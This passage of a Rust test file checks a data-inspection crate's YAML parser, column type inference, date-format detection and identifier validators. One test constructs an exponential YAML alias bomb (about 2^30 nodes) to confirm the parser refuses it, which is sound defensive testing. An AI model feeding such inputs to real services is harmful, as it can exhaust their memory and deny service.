/// indentation was measured against the wrong reference column (the
/// synthetic column right after `key: `, rather than the key's own
/// real indentation), which not only produced an empty string but
/// also swallowed the *next* key entirely.
#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_literal_and_folded_block_scalars() {
    let v = yaml_doc("a: |\n  line one\n  line two\nb: >\n  folded one\n  folded two\n");
    assert_eq!(
        v,
        json!({"a": "line one\nline two\n", "b": "folded one folded two\n"})
    );
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_double_quoted_escapes() {
    let v = yaml_doc(r#"a: "hi\nthere\t\u00e9""#);
    assert_eq!(v, json!({"a": "hi\nthere\t\u{e9}"}));
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_strips_comments_outside_quotes() {
    let v = yaml_doc("a: 1 # comment\nb: 2\n");
    assert_eq!(v, json!({"a": 1, "b": 2}));
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_folds_a_multi_line_plain_scalar_and_keeps_reading_later_keys() {
    let v = yaml_doc("a: this is a very long\n  plain scalar continuing\nb: 2\n");
    assert_eq!(
        v,
        json!({"a": "this is a very long plain scalar continuing", "b": 2})
    );
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_honors_core_tags_including_on_a_quoted_scalar() {
    let v = yaml_doc("a: !!str 123\nb: !!int \"45\"\n");
    assert_eq!(v, json!({"a": "123", "b": 45}));
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_handles_arbitrary_nesting_depth() {
    let v = yaml_doc("a:\n  b:\n    c:\n      d: 1\n      e: [1, {f: 2}]\n");
    assert_eq!(v, json!({"a": {"b": {"c": {"d": 1, "e": [1, {"f": 2}]}}}}));
}

/// YAML 1.1's `yes`/`no`/`on`/`off` boolean words are deliberately
/// *not* coerced (matching this crate's own predecessor,
/// `serde_norway` - see that module's doc comment for why) - real,
/// checked evidence this matters: a real GitHub Actions workflow
/// file's top-level `on:` key, run through PyYAML's own default
/// `safe_load`, resolves to the boolean `True` rather than the
/// string `"on"` (the exact "Norway problem" this crate is named
/// after) - confirmed directly, not assumed, while validating this
/// parser against real files.
/// A real bug found via real-world validation: before
/// `strip_anchor_prefix` existed, `key: &anchor` (an anchor tag with
/// no other inline content, meaning "the real value is a nested
/// block on subsequent lines") was misread as the literal scalar
/// string `"&anchor"`, and - worse - the nested block it should have
/// introduced was silently orphaned (never consumed by anything, so
/// it just vanished from the output, taking the *next* sibling key
/// with it too). The anchored value itself is now read correctly;
/// only *dereferencing* it via `*anchor` elsewhere remains
/// unsupported (see the next test).
#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_reads_an_anchored_values_own_content_correctly() {
    let v = yaml_doc("defaults: &defaults\n  timeout: 30\nname: myapp\n");
    assert_eq!(v, json!({"defaults": {"timeout": 30}, "name": "myapp"}));
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_resolves_aliases_and_merge_keys() {
    let v = yaml_doc(
        "base: &b\n  timeout: 30\n  retries: 2\nextra: &e {region: eu}\n\
             prod:\n  <<: [*b, *e]\n  retries: 5\ncopy: *b\nlist:\n  - &x 7\n  - *x\n",
    );
    assert_eq!(
        v["prod"],
        json!({"retries": 5, "timeout": 30, "region": "eu"})
    );
    assert_eq!(v["copy"], json!({"timeout": 30, "retries": 2}));
    assert_eq!(v["list"], json!([7, 7]));
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_rejects_an_undefined_alias_and_an_alias_bomb() {
    let err = yaml_support::parse_yaml_documents("a: *nope\n").unwrap_err();
    assert!(err.to_string().contains("isn't defined"), "{err}");
    // Each level doubles the previous one: 2^30 nodes if expanded.
    let mut doc = String::from("l0: &l0 [x, x]\n");
    for i in 1..30 {
        doc.push_str(&format!("l{i}: &l{i} [*l{p}, *l{p}]\n", p = i - 1));
    }
    let err = yaml_support::parse_yaml_documents(&doc).unwrap_err();
    assert!(err.to_string().contains("alias-bomb"), "{err}");
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_anchors_are_scoped_to_their_document() {
    let err = yaml_support::parse_yaml_documents("a: &x 1\n---\nb: *x\n").unwrap_err();
    assert!(err.to_string().contains("isn't defined"), "{err}");
}

#[cfg(feature = "yaml")]
#[test]
fn yaml_parser_does_not_coerce_on_off_yes_no_to_booleans() {
    let v = yaml_doc("a: on\nb: off\nc: yes\nd: no\n");
    assert_eq!(v, json!({"a": "on", "b": "off", "c": "yes", "d": "no"}));
}

#[test]
fn suggest_ideal_type_flags_leading_zeros_already_lost_by_numeric_parse() {
    let (ideal, note) = suggest_ideal_type(&["02134", "90210"], "i64");
    assert_eq!(ideal, "String");
    assert!(note.contains("already lost"));
}

#[test]
fn suggest_ideal_type_leaves_a_note_when_leading_zeros_are_not_yet_lost() {
    let (ideal, note) = suggest_ideal_type(&["02134", "90210"], "String");
    assert_eq!(ideal, "String");
    assert!(!note.contains("already lost"));
}

#[test]
fn suggest_ideal_type_recognizes_bool_words() {
    let (ideal, _) = suggest_ideal_type(&["yes", "no", "Y"], "String");
    assert_eq!(ideal, "bool");
}

#[test]
fn suggest_ideal_type_recognizes_on_off_as_boolean() {
    // Found via a real-world sweep against php.ini-production (the
    // actual file shipped and deployed as-is on countless real PHP
    // servers): "On"/"Off" is PHP's own boolean directive convention
    // (also common in Apache and Windows .ini-style configs), but
    // wasn't in the original yes/no/true/false set at all, so real
    // directives like `engine = On` stayed an untyped enum/category
    // instead of resolving to bool.
    let (ideal, note) = suggest_ideal_type(&["On", "Off", "On"], "String");
    assert_eq!(ideal, "bool");
    assert!(note.contains("on/off"));
}

#[test]
fn suggest_ideal_type_recognizes_currency_formatted_numbers() {
    let (ideal, note) = suggest_ideal_type(&["$1,250.50", "$340.00"], "String");
    assert_eq!(ideal, "f64");
    assert_eq!(note, "numeric strings");
}

#[test]
fn suggest_ideal_type_detects_low_cardinality_as_a_category() {
    // Needs enough rows for the uniqueness ratio to clear the <5% bar -
    // 3 unique values repeated across 201 rows is ~1.5%, not the 3-in-6
    // majority a small example would give.
    let tiers = ["gold", "silver", "bronze"];
    let values: Vec<&str> = (0..201).map(|i| tiers[i % 3]).collect();
    let (ideal, note) = suggest_ideal_type(&values, "String");
    assert_eq!(ideal, "enum / category");
    assert!(note.contains("3 unique values"));
}

#[test]
fn suggest_ideal_type_falls_back_to_string_for_high_cardinality_text() {
    let values = ["alpha", "bravo", "charlie", "delta", "echo"];
    let (ideal, note) = suggest_ideal_type(&values, "String");
    assert_eq!(ideal, "String");
    assert!(note.is_empty());
}

#[test]
fn suggest_ideal_type_flags_a_constant_column_even_on_a_small_file() {
    // 8 rows, 1 unique value = 12.5% cardinality - the old ratio-only
    // check (< 5%) would have missed this entirely.
    let values = ["active"; 8];
    let (ideal, note) = suggest_ideal_type(&values, "String");
    assert_eq!(ideal, "enum / category");
    assert!(note.contains("constant"));
}

#[test]
fn matching_date_format_recognizes_rfc3339_with_z_and_numeric_offset() {
    assert_eq!(
        matching_date_format(&["2023-01-01T12:00:00Z", "2023-06-15T08:30:00.5Z"]),
        Some("%Y-%m-%dT%H:%M:%S%.fZ")
    );
    assert_eq!(
        matching_date_format(&["2023-01-01T12:00:00+0000"]),
        Some("%Y-%m-%dT%H:%M:%S%.f%z")
    );
    // %z accepts a colon offset too, not just the bare form.
    assert_eq!(
        matching_date_format(&["2023-01-01T12:00:00+00:00"]),
        Some("%Y-%m-%dT%H:%M:%S%.f%z")
    );
}

#[test]
fn matching_date_format_recognizes_international_and_full_month_variants() {
    assert_eq!(
        matching_date_format(&["15.01.2024", "20.02.2024"]),
        Some("%d.%m.%Y")
    );
    assert_eq!(
        matching_date_format(&["2024.01.15", "2024.02.20"]),
        Some("%Y.%m.%d")
    );
    assert_eq!(
        matching_date_format(&["January 15, 2024", "February 20, 2024"]),
        Some("%B %d, %Y")
    );
    assert_eq!(
        matching_date_format(&["15 January 2024", "20 February 2024"]),
        Some("%d %B %Y")
    );
}

#[test]
fn matching_date_format_recognizes_rfc2822_and_unix_ctime_forms() {
    // Both are real Jan 15 2024 / Feb 20 2024 dates, correctly labeled
    // Monday/Tuesday - chrono cross-validates %a against the parsed
    // date rather than treating it as a shape-only token, confirmed
    // separately by the mismatched-weekday test below.
    assert_eq!(
        matching_date_format(&[
            "Mon, 15 Jan 2024 10:00:00 +0000",
            "Tue, 20 Feb 2024 11:30:00 +0000"
        ]),
        Some("%a, %d %b %Y %H:%M:%S %z")
    );
    assert_eq!(
        matching_date_format(&["Mon Jan 15 10:00:00 2024", "Tue Feb 20 11:30:00 2024"]),
        Some("%a %b %d %H:%M:%S %Y")
    );
}

#[test]
fn matching_date_format_recognizes_rfc2822_with_literal_gmt_zone() {
    // Found via a real-world sweep of RSS feeds: BBC News's <pubDate>
    // uses a literal "GMT" zone rather than a numeric offset - the
    // same shape RFC 7231's HTTP Date-header grammar itself mandates.
    // %z rejects "GMT" outright (it's not a numeric offset), so this
    // needs its own format entry with "GMT" as literal text, distinct
    // from the numeric-offset RFC 2822 entry above.
    assert_eq!(
        matching_date_format(&[
            "Sun, 23 Aug 2026 21:22:17 GMT",
            "Sun, 23 Aug 2026 21:05:43 GMT"
        ]),
        Some("%a, %d %b %Y %H:%M:%S GMT")
    );
    // A column mixing the numeric-offset and literal-GMT shapes must
    // not silently match either format alone - "no partial credit"
    // applies to date-format detection the same as everywhere else.
    assert_eq!(
        matching_date_format(&[
            "Sun, 23 Aug 2026 21:22:17 GMT",
            "Sun, 23 Aug 2026 21:05:43 +0000"
        ]),
        None
    );
}

#[test]
fn matching_date_format_rejects_a_weekday_that_does_not_match_its_date() {
    // Jan 15 2024 was genuinely a Monday - claiming Tuesday must fail,
    // proving %a is cross-validated against the date, not just parsed
    // as an arbitrary three-letter token.
    assert_eq!(
        matching_date_format(&["Tue, 15 Jan 2024 10:00:00 +0000"]),
        None
    );
}

#[test]
fn matching_date_format_two_digit_year_takes_priority_over_four_digit_for_short_years() {
    // A real, pre-existing chrono characteristic this test locks in:
    // %Y accepts variable-width numeric input while parsing (it only
    // zero-pads on output), so "01/15/24" would otherwise silently
    // parse under %m/%d/%Y as year 24 AD instead of being recognized
    // as a 2-digit year. DATE_FORMATS orders %y forms before their %Y
    // counterparts specifically to prevent this - this test fails if
    // that ordering ever regresses.
    assert_eq!(
        matching_date_format(&["01/15/24", "02/20/24"]),
        Some("%m/%d/%y")
    );
    assert_eq!(
        matching_date_format(&["15/01/24", "20/02/24"]),
        Some("%d/%m/%y")
    );
    assert_eq!(
        matching_date_format(&["15-Jan-24", "20-Feb-24"]),
        Some("%d-%b-%y")
    );
    // A genuinely 4-digit year must still resolve to the %Y form - %y
    // correctly rejects the extra trailing digits rather than
    // truncating, so the fallback here is real, not coincidental.
    assert_eq!(
        matching_date_format(&["01/15/2024", "02/20/2024"]),
        Some("%m/%d/%Y")
    );
    assert_eq!(
        matching_date_format(&["15-Jan-2024", "20-Feb-2024"]),
        Some("%d-%b-%Y")
    );
}

#[test]
fn matching_date_format_recognizes_oracle_style_and_compact_iso_forms() {
    assert_eq!(
        matching_date_format(&["15-Jan-2024", "20-Feb-2024"]),
        Some("%d-%b-%Y")
    );
    assert_eq!(
        matching_date_format(&["20240115T100000", "20240220T113000"]),
        Some("%Y%m%dT%H%M%S")
    );
}

#[test]
fn matching_date_format_recognizes_datetime_variants_without_seconds() {
    assert_eq!(
        matching_date_format(&["2024-01-15 10:00", "2024-02-20 11:30"]),
        Some("%Y-%m-%d %H:%M")
    );
    assert_eq!(
        matching_date_format(&["2024-01-15T10:00", "2024-02-20T11:30"]),
        Some("%Y-%m-%dT%H:%M")
    );
    assert_eq!(
        matching_date_format(&["01/15/2024 10:00", "02/20/2024 11:30"]),
        Some("%m/%d/%Y %H:%M")
    );
    assert_eq!(
        matching_date_format(&["01/15/2024 10:00:00 AM", "02/20/2024 11:30:00 AM"]),
        Some("%m/%d/%Y %I:%M:%S %p")
    );
}

#[test]
fn matching_time_format_recognizes_24h_and_12h_clock_forms() {
    assert_eq!(
        matching_time_format(&["14:30:00", "09:00:00"]),
        Some("%H:%M:%S%.f")
    );
    assert_eq!(matching_time_format(&["14:30", "09:00"]), Some("%H:%M"));
    assert_eq!(matching_time_format(&["not-a-time"]), None);
}

#[test]
fn suggest_ideal_type_prefers_date_and_time_formats_over_leading_zero() {
    // "01/15/2024" and "09:00:00" both have a leading-zero-then-digit
    // prefix, but they're structured dates/times, not IDs that lost a
    // zero - the more specific match must win.
    let (ideal, _) = suggest_ideal_type(&["01/15/2024", "02/20/2024"], "String");
    assert_eq!(ideal, "NaiveDate / DateTime");

    let (ideal, note) = suggest_ideal_type(&["09:00:00", "14:30:00"], "String");
    assert_eq!(ideal, "NaiveTime");
    assert!(!note.contains("leading zeros"));
}

#[test]
fn normalize_numeric_str_handles_parens_negative_percent_and_currency() {
    assert_eq!(
        normalize_numeric_str("(123.45)"),
        (Cow::Borrowed("-123.45"), false)
    );
    assert_eq!(normalize_numeric_str("45%"), (Cow::Borrowed("45"), true));
    assert_eq!(
        normalize_numeric_str("€1,250.50"),
        (Cow::Borrowed("1250.50"), false)
    );
    assert_eq!(
        normalize_numeric_str("  42  "),
        (Cow::Borrowed("42"), false)
    );
    assert_eq!(normalize_numeric_str("(8%)"), (Cow::Borrowed("-8"), true));
}

/// A genuine correctness pitfall the `Cow`-returning rewrite of this
/// function (see its own doc comment) could have introduced: stripping
/// a currency symbol can change what the value's own *first*
/// character is. `"$-123"` doesn't start with `-` before the `$` is
/// stripped, but does afterward - so a fast path that decided
/// "already starts with `-`, no need to prepend one" by checking the
/// *pre-stripping* string would wrongly conclude a parenthesized
/// `"($-1,234.56)"` still needs a `-` prepended after its symbols are
/// stripped, producing the doubled sign `"--1234.56"` instead of the
/// correct `"-1234.56"`. Locked in directly, not just reasoned
/// through, since this is exactly the kind of subtle sign-handling
/// bug this project's own adversarial-testing discipline exists to
/// catch before it ships.
#[test]
fn normalize_numeric_str_does_not_double_the_sign_when_a_symbol_precedes_a_literal_minus() {
    assert_eq!(
        normalize_numeric_str("$-123"),
        (Cow::Borrowed("-123"), false)
    );
    assert_eq!(
        normalize_numeric_str("($-1,234.56)"),
        (Cow::Borrowed("-1234.56"), false)
    );
}

#[test]
fn suggest_ideal_type_recognizes_percentages_and_parenthesized_negatives() {
    let (ideal, note) = suggest_ideal_type(&["45%", "10%", "8%"], "String");
    assert_eq!(ideal, "i64");
    assert!(note.contains('%'));

    let (ideal, note) = suggest_ideal_type(&["(120.50)", "300.00", "(12.00)"], "String");
    assert_eq!(ideal, "f64");
    assert!(!note.contains('%'));
}

#[test]
fn suggest_ideal_type_flags_a_literal_infinity_or_nan_value_as_non_finite() {
    // Rust's f64 parser accepts "infinity"/"nan" (any case, signed) as
    // real IEEE-754 values, not a parse error - a stray one in an
    // otherwise-clean numeric column must not sail through silently.
    for word in ["infinity", "Infinity", "-infinity", "inf", "NaN", "+inf"] {
        let (ideal, note) = suggest_ideal_type(&["42.5", word, "100"], "String");
        assert_eq!(ideal, "f64", "word={word}");
        assert!(note.contains("non-finite"), "word={word} note={note}");
    }
}

#[test]
fn suggest_ideal_type_does_not_flag_precision_loss_for_ordinary_i64_sized_values() {
    // A stray non-numeric-shaped value (here, "infinity") blocking the
    // i64 gate must not cause perfectly ordinary small integers in the
    // same column to be wrongly flagged as "overflowed i64" once the
    // whole column falls through to the f64 branch.
    let (ideal, note) = suggest_ideal_type(&["100", "200", "infinity"], "String");
    assert_eq!(ideal, "f64");
    assert!(note.contains("non-finite"));
    assert!(!note.contains("exceed i64"), "note={note}");
}

#[test]
fn suggest_ideal_type_flags_precision_loss_for_values_beyond_i64_range() {
    // These all overflow i64 (max ~9.2e18) and are therefore already
    // past f64's exact-integer range (2^53, ~9e15) too - representing
    // them as float is guaranteed to lose real digits.
    let (ideal, note) = suggest_ideal_type(
        &[
            "123456789012345678901",
            "999999999999999999999",
            "555555555555555555555",
        ],
        "String",
    );
    assert_eq!(ideal, "f64");
    assert!(note.contains("exceed i64"), "note={note}");
    assert!(!note.contains("non-finite"), "note={note}");
}

#[test]
fn is_plain_integer_literal_rejects_decimals_signs_and_empty_strings() {
    assert!(is_plain_integer_literal("123"));
    assert!(is_plain_integer_literal("-123"));
    assert!(!is_plain_integer_literal("12.3"));
    assert!(!is_plain_integer_literal("1e10"));
    assert!(!is_plain_integer_literal(""));
    assert!(!is_plain_integer_literal("-"));
}

#[test]
fn parse_prefixed_int_decodes_hex_binary_and_octal_but_not_bare_hex() {
    assert_eq!(parse_prefixed_int("0x1A"), Some(26));
    assert_eq!(parse_prefixed_int("0b1010"), Some(10));
    assert_eq!(parse_prefixed_int("0o17"), Some(15));
    assert_eq!(parse_prefixed_int("1A"), None); // no prefix - not matched
    assert_eq!(parse_prefixed_int("0x"), None); // prefix with nothing after it
}

#[test]
fn suggest_ideal_type_recognizes_base_prefixed_literals() {
    let (ideal, note) = suggest_ideal_type(&["0x1A", "0xFF", "0x00"], "String");
    assert_eq!(ideal, "i64");
    assert!(note.contains("0x"));
}

#[test]
fn is_mac_address_requires_six_hex_pairs_and_rejects_ipv6_shaped_strings() {
    assert!(is_mac_address("00:1A:2B:3C:4D:5E"));
    assert!(is_mac_address("00-1A-2B-3C-4D-5E"));
    assert!(!is_mac_address("2001:db8::1")); // IPv6, not a MAC
    assert!(!is_mac_address("00:1A:2B:3C:4D")); // only 5 groups
}

#[test]
fn is_iban_validates_real_ibans_and_rejects_a_corrupted_checksum() {
    assert!(is_iban("GB29NWBK60161331926819"));
    assert!(is_iban("DE89370400440532013000"));
    assert!(is_iban("FR1420041010050500013M02606")); // letter in the BBAN
    assert!(!is_iban("GB29NWBK60161331926820")); // last digit tampered
    assert!(!is_iban("not an iban at all"));
}

#[test]
fn is_credit_card_number_validates_luhn_and_rejects_a_bad_checksum() {
    assert!(is_credit_card_number("4111111111111111")); // standard test Visa number
    assert!(is_credit_card_number("4111 1111 1111 1111")); // spaces tolerated
    assert!(!is_credit_card_number("4111111111111112")); // tampered last digit
    assert!(!is_credit_card_number("123")); // too short
}

#[test]
fn ean_check_digit_valid_accepts_known_real_ean13_upc_a_and_isbn13() {
    assert!(ean_check_digit_valid(&digits_of("4006381333931").unwrap()));
    assert!(ean_check_digit_valid(&digits_of("036000291452").unwrap()));
    assert!(ean_check_digit_valid(&digits_of("9780306406157").unwrap()));
    assert!(!ean_check_digit_valid(&digits_of("4006381333930").unwrap())); // tampered
}

#[test]
fn is_isbn10_accepts_a_known_valid_isbn_and_an_x_check_digit() {
    assert!(is_isbn10("0306406152"));
    assert!(!is_isbn10("0306406153")); // tampered
    assert!(is_isbn10("097522980X"));
}

#[test]
fn is_isbn13_requires_the_bookland_prefix_not_just_a_valid_checksum() {
    assert!(is_isbn13("9780306406157"));
    assert!(!is_isbn13("4006381333931")); // valid EAN-13 checksum, but no 978/979 prefix
}

#[test]
fn is_ean_or_upc_accepts_12_or_13_digit_checksummed_barcodes() {
    assert!(is_ean_or_upc("4006381333931")); // EAN-13
    assert!(is_ean_or_upc("036000291452")); // UPC-A
    assert!(!is_ean_or_upc("036000291453")); // tampered
}

#[test]
fn suggest_ideal_type_recognizes_isbn_and_ean_upc() {
    let (ideal, _) = suggest_ideal_type(&["0306406152", "097522980X"], "String");
    assert_eq!(ideal, "ISBN-10");

    let (ideal, _) = suggest_ideal_type(&["9780306406157"], "String");
    assert_eq!(ideal, "ISBN-13");

    let (ideal, _) = suggest_ideal_type(&["4006381333931", "036000291452"], "String");
    assert_eq!(ideal, "EAN-13 / UPC-A");
}

#[test]
fn is_semver_accepts_core_prerelease_and_build_forms_rejects_leading_zeros() {
    assert!(is_semver("1.2.3"));
    assert!(is_semver("2.0.0-beta.1"));
    assert!(is_semver("1.0.0+build.123"));
    assert!(is_semver("1.0.0-rc.1+build.5"));
    assert!(!is_semver("01.2.3")); // leading zero on a numeric identifier
    assert!(!is_semver("1.2")); // only 2 components
    assert!(!is_semver("1.2.3.4")); // 4 components - would be an IPv4 octet count instead
}

#[test]
fn is_embedded_json_accepts_object_and_array_but_not_a_bare_scalar() {
    assert!(is_embedded_json(r#"{"a":1,"b":2}"#));
    assert!(is_embedded_json("[1,2,3]"));
    assert!(!is_embedded_json("5")); // bare scalar - handled by the numeric check instead
    assert!(!is_embedded_json("not json"));
}

#[test]
fn suggest_ideal_type_recognizes_semver_and_embedded_json() {
    let (ideal, _) = suggest_ideal_type(&["1.2.3", "2.0.0-beta.1"], "String");
    assert_eq!(ideal, "SemVer");

    let (ideal, note) = suggest_ideal_type(&[r#"{"a":1}"#, "[1,2,3]"], "String");
    assert_eq!(ideal, "String");
    assert!(note.contains("embedded JSON"));
}

#[test]
fn suggest_ideal_type_recognizes_iban_and_credit_card_number() {
    let (ideal, _) = suggest_ideal_type(
        &["GB29NWBK60161331926819", "DE89370400440532013000"],
        "String",
    );
    assert_eq!(ideal, "IBAN");

    let (ideal, _) = suggest_ideal_type(&["4111111111111111", "5500005555555559"], "String");
    assert_eq!(ideal, "Credit Card Number");
}

#[test]
fn is_hex_color_accepts_all_four_lengths_and_rejects_near_misses() {
    assert!(is_hex_color("#FF5733"));
    assert!(is_hex_color("#fff"));
    assert!(is_hex_color("#00000000"));
    assert!(!is_hex_color("FF5733")); // missing '#'
    assert!(!is_hex_color("#GG5733")); // non-hex digit
    assert!(!is_hex_color("#FF573")); // 5 digits - not 3/4/6/8
}

#[test]
fn is_imei_validates_a_known_real_imei_and_rejects_a_tampered_one() {
    // A widely-used reference IMEI in Luhn-algorithm documentation.
    assert!(is_imei("490154203237518"));
    assert!(!is_imei("490154203237519")); // last digit tampered
    assert!(!is_imei("49015420323751")); // 14 digits, too short
}

#[test]
fn suggest_ideal_type_recognizes_hex_color_and_imei() {
    let (ideal, _) = suggest_ideal_type(&["#FF5733", "#00FF00", "#000"], "String");
    assert_eq!(ideal, "Hex Color");

    let (ideal, _) = suggest_ideal_type(&["490154203237518"], "String");
    assert_eq!(ideal, "IMEI");
}

// The canonical reference VIN used throughout VIN-checksum
// documentation, hand-recomputed independently (not just trusted from
// is_vin's own output) before being relied on:
//   positions:  1=1 2=H 3=G 4=C 5=M 6=8 7=2 8=6 9=3 10=3 11=A 12=0 13=0 14=4 15=3 16=5 17=2
//   values:     1  8  7  3  4  8  2  6  -  3  1  0  0  4  3  5  2   (position 9 excluded, weight 0)
//   weights:    8  7  6  5  4  3  2 10  0  9  8  7  6  5  4  3  2
//   products:   8 56 42 15 16 24 4 60  0 27  8  0  0 20 12 15  4
//   sum = 311, 311 % 11 = 3 -> expected check digit '3', matches position 9's '3'.
const REFERENCE_VIN: &str = "1HGCM82633A004352";

#[test]
fn is_vin_validates_the_canonical_reference_vin_and_rejects_a_tampered_one() {
    assert!(is_vin(REFERENCE_VIN));
    assert!(!is_vin("1HGCM82633A004353")); // check digit off by one
    assert!(!is_vin("1HGCM82633A00435")); // 16 chars, too short
    assert!(!is_vin("1HGCM82633A0043522")); // 18 chars, too long
    assert!(!is_vin("1HGCM8263IA004352")); // contains 'I' - not a valid VIN character
}

#[test]
fn vin_char_value_excludes_i_o_and_q() {
    assert_eq!(vin_char_value(b'I'), None);
    assert_eq!(vin_char_value(b'O'), None);
    assert_eq!(vin_char_value(b'Q'), None);
    assert_eq!(vin_char_value(b'A'), Some(1));
    assert_eq!(vin_char_value(b'9'), Some(9));
}

#[test]
fn suggest_ideal_type_recognizes_vin() {
    let (ideal, note) = suggest_ideal_type(&[REFERENCE_VIN], "String");
    assert_eq!(ideal, "VIN");
    assert!(note.contains("Vehicle Identification Number"));
}

#[test]
fn is_cidr_validates_address_and_prefix_range_for_v4_and_v6() {
    assert!(is_cidr("192.168.1.0/24"));
    assert!(is_cidr("10.0.0.0/8"));
    assert!(is_cidr("2001:db8::/32"));
    assert!(is_cidr("::/0"));
    assert!(!is_cidr("192.168.1.0/33")); // IPv4 prefix max is 32
    assert!(!is_cidr("2001:db8::/129")); // IPv6 prefix max is 128
    assert!(!is_cidr("192.168.1.0")); // no prefix at all
    assert!(!is_cidr("not-an-address/24"));
    assert!(!is_cidr("192.168.1.256/24")); // invalid octet
}

#[test]
fn suggest_ideal_type_recognizes_cidr() {
    let (ideal, note) = suggest_ideal_type(&["192.168.1.0/24", "10.0.0.0/8"], "String");
    assert_eq!(ideal, "CIDR");
    assert!(note.contains("CIDR"));
}

// jwt.io's own canonical example token - the header decodes to
// {"alg":"HS256","typ":"JWT"}, the payload to a claims object.
const REFERENCE_JWT: &str = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";

#[test]
fn base64url_decode_matches_a_known_jwt_header_and_rejects_padding_free_edge_cases() {
    let decoded = base64url_decode("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9").unwrap();
    assert_eq!(
        String::from_utf8(decoded).unwrap(),
        r#"{"alg":"HS256","typ":"JWT"}"#
    );
    assert!(base64url_decode("").is_none());
    assert!(base64url_decode("not valid base64url!!").is_none());
}

#[test]
fn is_jwt_validates_a_real_token_and_rejects_near_misses() {
    assert!(is_jwt(REFERENCE_JWT));
    assert!(!is_jwt("not.a.jwt")); // segments don't decode to JSON objects
    assert!(!is_jwt("only.two")); // only 2 segments
    assert!(!is_jwt("a.b.c.d")); // 4 segments
    assert!(!is_jwt("..")); // empty segments
    // header decodes to a JSON array, not an object - RFC 7519 requires
    // both header and payload to be objects.
    let array_header = "WyJhIiwiYiJd"; // base64url("[\"a\",\"b\"]")
    assert!(!is_jwt(&format!("{array_header}.{array_header}.sig")));
}

#[test]
fn suggest_ideal_type_recognizes_jwt() {
    let (ideal, note) = suggest_ideal_type(&[REFERENCE_JWT], "String");
    assert_eq!(ideal, "JWT");
    assert!(note.contains("JSON Web Token"));
}

#[test]
fn is_lat_lon_pair_requires_decimals_and_valid_ranges() {
    assert!(is_lat_lon_pair("40.7128,-74.0060")); // New York
    assert!(is_lat_lon_pair("-33.8688, 151.2093")); // Sydney, with a space
    assert!(!is_lat_lon_pair("1,2")); // no decimal point at all - too weak a signal
    assert!(!is_lat_lon_pair("91.0,0.0")); // latitude out of range
    assert!(!is_lat_lon_pair("0.0,181.0")); // longitude out of range
    assert!(!is_lat_lon_pair("40.7128")); // no comma at all
    assert!(!is_lat_lon_pair("40.7128,-74.0060,10.5")); // 3 components, not a pair
}

#[test]
fn suggest_ideal_type_recognizes_geographic_coordinates() {
    let (ideal, note) = suggest_ideal_type(&["40.7128,-74.0060", "51.5074,-0.1278"], "String");
    assert_eq!(ideal, "Geographic Coordinates");
    assert!(note.contains("lat,lon"));
}

#[test]
fn is_wkt_geometry_accepts_standard_keywords_and_rejects_near_misses() {
    assert!(is_wkt_geometry("POINT(30 10)"));
    assert!(is_wkt_geometry("LINESTRING(30 10, 10 30, 40 40)"));
    assert!(is_wkt_geometry(
        "POLYGON((30 10, 40 40, 20 40, 10 20, 30 10))"
    ));
    assert!(is_wkt_geometry("point(30 10)")); // case-insensitive keyword
    assert!(!is_wkt_geometry("CIRCLE(30 10, 5)")); // not a real WKT keyword
    assert!(!is_wkt_geometry("POINT30 10")); // missing parens entirely
    assert!(!is_wkt_geometry("POINT(30 10")); // unterminated - missing ')'
    assert!(!is_wkt_geometry("POINT(30 abc)")); // letters aren't valid coordinate content
    // A collection nests other geometries, so it needs the recursive
    // grammar the old character check couldn't give it.
    assert!(is_wkt_geometry("GEOMETRYCOLLECTION(POINT(4 6))"));
    assert!(!is_wkt_geometry("GEOMETRYCOLLECTION(POINT(4 6)"));
    assert!(!is_wkt_geometry("GEOMETRYCOLLECTION(CIRCLE(4 6))"));
}

#[test]
fn suggest_ideal_type_recognizes_wkt_geometry() {
    let (ideal, note) = suggest_ideal_type(&["POINT(30 10)", "LINESTRING(30 10, 10 30)"], "String");
    assert_eq!(ideal, "WKT Geometry");
    assert!(note.contains("Well-Known Text"));
}

#[test]
fn is_cron_expression_accepts_standard_forms_and_rejects_out_of_range_fields() {
    assert!(is_cron_expression("0 0 * * *")); // daily at midnight
    assert!(is_cron_expression("*/15 * * * *")); // every 15 minutes
    assert!(is_cron_expression("0 9-17 * * 1-5")); // hourly, 9-5, weekdays
    assert!(is_cron_expression("0,30 * * * *")); // list: every 0 and 30 min
    assert!(!is_cron_expression("0 0 * *")); // only 4 fields
    assert!(!is_cron_expression("60 0 * * *")); // minute 60 - max is 59
    assert!(!is_cron_expression("0 0 * * 8")); // day-of-week 8 - max is 7
    assert!(!is_cron_expression("0 0 32 * *")); // day-of-month 32 - max is 31
    assert!(!is_cron_expression("a b c d e")); // not numeric or '*' at all
}

#[test]
fn suggest_ideal_type_recognizes_cron_expression() {
    let (ideal, note) = suggest_ideal_type(&["0 0 * * *", "*/15 * * * *"], "String");
    assert_eq!(ideal, "Cron Expression");
    assert!(note.contains("cron"));
}

#[test]
fn hash_digest_kind_classifies_by_exact_length_and_rejects_non_hex_or_mixed_lengths() {
    let md5 = "d41d8cd98f00b204e9800998ecf8427e"; // 32 hex chars
    let sha1 = "da39a3ee5e6b4b0d3255bfef95601890afd80709"; // 40 hex chars
    let sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"; // 64 hex chars
    assert_eq!(hash_digest_kind(md5), Some("MD5"));
    assert_eq!(hash_digest_kind(sha1), Some("SHA-1"));
    assert_eq!(hash_digest_kind(sha256), Some("SHA-256"));
    assert_eq!(hash_digest_kind("not hex at all, wrong length"), None);
    assert_eq!(hash_digest_kind("d41d8cd98f00b204e9800998ecf842"), None); // 30 hex chars, no match
}

#[test]
